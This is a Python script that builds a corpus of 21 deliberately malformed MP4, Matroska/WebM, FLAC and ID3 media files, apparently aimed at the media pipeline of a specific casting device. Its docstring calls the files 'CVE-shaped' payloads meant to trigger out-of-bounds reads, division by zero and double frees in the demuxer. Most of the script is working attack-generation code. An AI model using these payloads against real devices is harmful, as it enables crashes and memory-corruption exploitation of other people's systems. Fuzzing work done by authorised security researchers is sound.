#!/usr/bin/env python3
"""gen5.py - targeted, CVE-shaped structural payloads for the cast_shell 3.78 native
media pipeline (mp4/mkv/webm/flac/mkv). NOT random mutation: each payload attacks a
specific parser field/structure class that had memory-corruption CVEs in the
2019-2022 Chromium/FFmpeg era. Each file is accompanied by a manifest entry naming
the class it targets. Served as direct LOAD (bypasses DASH, proven to reach demuxer).
"""
import io, json, os, struct, subprocess, sys, shutil

OUT = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "corpus5")
os.makedirs(OUT, exist_ok=True)
SRC = "/tmp/c5src"
os.makedirs(SRC, exist_ok=True)

def ffmpeg_gen(name, args):
    p = os.path.join(SRC, name)
    args = [a.replace('","-','"%s') if False else a for a in args]
    # replace trailing "-" output spec with the real path
    args = list(args)
    if args and args[-1] == "-": args[-1] = p
    cmd = ["ffmpeg", "-y", "-loglevel", "error"] + args
    r = subprocess.run(cmd, capture_output=True, text=True, errors="replace")
    return p if os.path.exists(p) and os.path.getsize(p) > 0 else None

def build_corpus():
    files = {}
    files["h264.mp4"] = ffmpeg_gen("h264.mp4", [
        "-f","lavfi","-i","testsrc=size=320x240:rate=15:duration=2","-c:v","libx264",
        "-pix_fmt","yuv420p","-movflags","+faststart","-shortest","-f","mp4","-"])
    files["h265.mp4"] = ffmpeg_gen("h265.mp4", [
        "-f","lavfi","-i","testsrc=size=320x240:rate=15:duration=2","-c:v","libx265",
        "-pix_fmt","yuv420p","-shortest","-f","mp4","-"])
    files["vp9.webm"] = ffmpeg_gen("vp9.webm", [
        "-f","lavfi","-i","testsrc=size=320x240:rate=15:duration=2","-c:v","libvpx-vp9",
        "-b:v","300k","-f","webm","-"])
    files["opus.webm"] = ffmpeg_gen("opus.webm", [
        "-f","lavfi","-i","sine=frequency=440:duration=3","-c:a","libopus",
        "-f","webm","-"])
    files["flac.flac"] = ffmpeg_gen("flac.flac", [
        "-f","lavfi","-i","sine=frequency=440:duration=3","-c:a","flac","-"])
    files["aac.m4a"] = ffmpeg_gen("aac.m4a", [
        "-f","lavfi","-i","sine=frequency=440:duration=3","-c:a","aac","-f","ipod","-"])
    files["mkv.mp4"] = ffmpeg_gen("mkv.mp4", [
        "-f","lavfi","-i","testsrc=size=320x240:rate=15:duration=2","-c:v","libx264",
        "-c:a","aac","-shortest","-f","matroska","-"])
    return files

def rd(p): return bytearray(open(p,"rb").read())
def wr(mid, fname, ctype, cls, data, note):
    open(os.path.join(OUT, fname),"wb").write(bytes(data))
    MAN[mid] = {"file": fname, "ctype": ctype, "class": cls, "note": note}

MAN = {}

# ---- structural helpers -------------------------------------------------
CONTAINERS = {b"moov",b"trak",b"mdia",b"minf",b"stbl",b"udta",b"edts",b"dinf",b"stsd"}

def find_box(buf, tag, start=0, end=None, depth=0):
    """Recursive ISO-BMFF box walk; returns (offset, size) of first box with tag."""
    end = len(buf) if end is None else end
    i = start
    while i + 8 <= end:
        size = struct.unpack_from(">I", buf, i)[0]
        t = bytes(buf[i+4:i+8])
        if size == 1:
            size = struct.unpack_from(">Q", buf, i+8)[0]
        if size < 8:
            break
        if t == tag:
            return i, size
        if t in CONTAINERS and depth < 8:
            off, sz = find_box(buf, tag, i+8, min(i+size, end), depth+1)
            if off is not None:
                return off, sz
        i += size
    return None, None

def patch_be32(buf, off, val):
    struct.pack_into(">I", buf, off, val & 0xffffffff)
def patch_be64(buf, off, val):
    struct.pack_into(">Q", buf, off, val)

def main():
    src = build_corpus()
    json.dump({k: (v, os.path.getsize(v) if v else 0) for k,v in src.items()},
              open(os.path.join(OUT,"_src.json"),"w"), indent=1)
    if not src.get("h264.mp4"):
        print("FATAL: corpus generation failed"); sys.exit(1)

    mp4 = src["h264.mp4"]

    # C1: stsz sample_count larger than actual samples -> reader over-runs table
    b = rd(mp4); i, sz = find_box(b, b"stsz")
    if i:
        patch_be32(b, i+8+4, 0x7fffffff)          # sample_count
        wr("c1_stsz_count","c1_stsz_count.mp4","video/mp4","demux-mp4",b,
           "stsz.sample_count=2^31-1 (reader over-reads sample table)")

    # C2: stco/co64 chunk offset beyond EOF -> OOB read
    b = rd(mp4); i, sz = find_box(b, b"stco")
    if i:
        n = struct.unpack_from(">I", b, i+8)[0]
        if n >= 1: patch_be32(b, i+12, 0xfffffff0)
        wr("c2_stco_oob","c2_stco_oob.mp4","video/mp4","demux-mp4",b,
           "stco offset 0xfffffff0 (past EOF)")
    b = rd(mp4); i, sz = find_box(b, b"co64")
    if i:
        n = struct.unpack_from(">I", b, i+8)[0]
        if n >= 1: patch_be64(b, i+12, 0xffffffffffffff00)
        wr("c3_co64_oob","c3_co64_oob.mp4","video/mp4","demux-mp4",b,
           "co64 offset 2^64-256")

    # C4: stts entry_count huge with tiny table -> OOB read on sample-to-chunk map
    b = rd(mp4); i, sz = find_box(b, b"stts")
    if i:
        patch_be32(b, i+8, 0x00100000)            # entry_count
        wr("c4_stts_count","c4_stts_count.mp4","video/mp4","demux-mp4",b,
           "stts.entry_count huge vs table size")

    # C5: stsc entry with first_chunk beyond sample count / sample_count huge
    b = rd(mp4); i, sz = find_box(b, b"stsc")
    if i:
        n = struct.unpack_from(">I", b, i+8)[0]
        if n >= 1:
            patch_be32(b, i+12+4, 0x40000000)     # first_chunk of first entry
            patch_be32(b, i+12+8, 0x3fffffff)     # samples_per_chunk
        wr("c5_stsc_oob","c5_stsc_oob.mp4","video/mp4","demux-mp4",b,
           "stsc first_chunk/samples_per_chunk absurd")

    # C6: mvhd duration/ timescale=0 -> div-by-zero / huge duration
    b = rd(mp4); i, sz = find_box(b, b"mvhd")
    if i:
        patch_be32(b, i+8+4+12, 0)                # timescale = 0
        patch_be64(b, i+8+4+16, 0xffffffffffffffff)
        wr("c6_mvhd_timescale0","c6_mvhd_timescale0.mp4","video/mp4","demux-mp4",b,
           "mvhd.timescale=0, duration=2^64-1")

    # C7: tkhd/stsd nested box size = 1 (64-bit size) truncated
    b = rd(mp4)
    i, sz = find_box(b, b"stsd")
    if i:
        # make stsd declare size 1 => large-size form but no extended field
        patch_be32(b, i, 1)
        wr("c7_stsd_size1","c7_stsd_size1.mp4","video/mp4","demux-mp4",b,
           "stsd box size=1 (64-bit largesize) without extended size field")

    # C8: overlapping mdat (offset beyond file end)
    b = rd(mp4); i, sz = find_box(b, b"mdat")
    if i:
        patch_be32(b, i, 0x7fffff00)
        wr("c8_mdat_overlap","c8_mdat_overlap.mp4","video/mp4","demux-mp4",b,
           "mdat size larger than file")

    # C9: moov at end (normal) but with duplicate stbl -> double free class
    b = rd(mp4)
    i, sz = find_box(b, b"stbl")
    if i:
        stbl = bytes(b[i:i+sz])
        moov_i, moov_sz = find_box(b, b"moov")
        if moov_i:
            b2 = bytearray(b[:moov_i+moov_sz]) + stbl + bytearray(b[moov_i+moov_sz:])
            wr("c9_dup_stbl","c9_dup_stbl.mp4","video/mp4","demux-mp4",b2,
               "duplicate stbl appended after moov (re-parse/double-free class)")

    # C10: avcC with SPS/PPS count 0 and absurd length size
    b = rd(mp4); i, sz = find_box(b, b"avcC")
    if i:
        b[i+8+4] = 0                 # lengthSizeMinusOne -> 0 (0-byte lengths)
        wr("c10_avcc_lensize0","c10_avcc_lensize0.mp4","video/mp4","decoder-h264",b,
           "avcC.lengthSizeMinusOne=0")
    # avcC SPS count max
    b = rd(mp4); i, sz = find_box(b, b"avcC")
    if i:
        b[i+8+5] = 32
        wr("c11_avcc_sps32","c11_avcc_sps32.mp4","video/mp4","decoder-h264",b,
           "avcC declares 32 SPS entries")

    # ---- Matroska / WebM classes --------------------------------------
    if src.get("mkv.mp4"):
        mk = src["mkv.mp4"]
        # C12: Segment size = 0x7fffffffffffffff (unknown-size EBML) + huge Cluster
        b = bytearray(rd(mk))
        # find Segment (ID 0x18538067) - set data size to all-1s (8-byte VINT max)
        idx = bytes(b).find(bytes.fromhex("18538067"))
        if idx > 0:
            # data size field follows 4-byte id
            b[idx+4:idx+12] = bytes.fromhex("01ffffffffffffff")
            wr("c12_mkv_seg_unknown","c12_mkv_seg_unknown.mkv","video/x-matroska","demux-mkv",b,
               "Segment size = unknown (max VINT)")
        # C13: Tracks with absurd TrackNumber/TrackType and CodecDelay huge
        idx = bytes(b).find(bytes.fromhex("1654AE6B"))   # TrackType element
        if idx > 0:
            b[idx+5] = 0x7f
            wr("c13_mkv_tracktype","c13_mkv_tracktype.mkv","video/x-matroska","demux-mkv",b,
               "TrackType = 127")
        # C14: Truncated EBML header with depth bomb-ish element ids
        b = bytearray(rd(mk)[:200])
        wr("c14_mkv_trunc_head","c14_mkv_trunc_head.mkv","video/x-matroska","demux-mkv",b,
           "Matroska truncated at 200 bytes mid-EBML")

    if src.get("vp9.webm"):
        w = src["vp9.webm"]
        b = bytearray(rd(w))
        idx = bytes(b).find(bytes.fromhex("1654AE6B"))
        if idx > 0:
            b[idx+5] = 0x7f
            wr("c15_webm_tracktype","c15_webm_tracktype.webm","video/webm","demux-mkv",b,
               "WebM TrackType=127")

    # ---- FLAC / audio container classes -------------------------------
    if src.get("flac.flac"):
        f = src["flac.flac"]
        b = rd(f)
        # STREAMINFO: set total samples / blocksize absurd
        off = b.find(b"fLaC") + 4
        if off > 4:
            struct.pack_into(">H", b, off+4, 0xffff)      # blocksize min/max
            patch_be64(b, off+10, 0xfffffffffffff8)        # total samples ~ 2^52
            wr("c16_flac_streaminfo","c16_flac_streaminfo.flac","audio/flac","demux-flac",b,
               "FLAC STREAMINFO blocksize/total-samples absurd")
        # truncated metadata blocks
        wr("c17_flac_trunc","c17_flac_trunc.flac","audio/flac","demux-flac",
           rd(f)[:128],"FLAC truncated to 128 bytes in metadata")

    if src.get("opus.webm"):
        op = src["opus.webm"]
        b = rd(op)
        i = bytes(b).find(b"fLaC")
        # OpusHead inside webm: just truncate + flip Duration element
        b2 = bytearray(rd(op))
        idx = bytes(b2).find(bytes.fromhex("4489"))   # Duration (float) element
        if idx > 0:
            b2[idx+4:idx+8] = bytes.fromhex("7ff00000")  # +inf float
            wr("c18_opus_duration_inf","c18_opus_duration_inf.webm","audio/webm","demux-mkv",b2,
               "WebM Duration = +inf")

    # ---- ADTS / raw streams -------------------------------------------
    # C19: mp3 with giant ID3 tag claiming huge size
    id3 = bytearray(b"ID3\x03\x00\x00" + bytes([0x7f,0xff,0x7f,0x00]))
    if src.get("aac.m4a"):
        pass
    wr("c19_id3_hugesize","c19_id3_hugesize.mp3","audio/mpeg",
       "demux-id3", id3 + bytes(1024),
       "ID3v2 size field = 0x7ffff00 with tiny body")

    # C20: mp4 with moov before mdat but mdat size 0 (no samples)
    b = rd(mp4); i, sz = find_box(b, b"mdat")
    if i:
        patch_be32(b, i, 8)
        wr("c20_mdat_empty","c20_mdat_empty.mp4","video/mp4","demux-mp4",b,
           "mdat size=8 (no samples)")

    # C21: sample table claiming more samples than mdat can hold (truncation race)
    b = rd(mp4)
    i, sz = find_box(b, b"stsz")
    if i:
        struct.pack_into(">I", b, i+8+4, 0x00002000)
        wr("c21_stsz_trunc","c21_stsz_trunc.mp4","video/mp4","demux-mp4",b,
           "stsz claims 8192 samples, data truncated")

    json.dump(MAN, open(os.path.join(OUT,"manifest.json"),"w"), indent=1)
    print(f"gen5: {len(MAN)} payloads -> {OUT}")
    for k in sorted(MAN): print(" ", k, MAN[k]["class"], MAN[k]["note"])

if __name__ == "__main__":
    main()
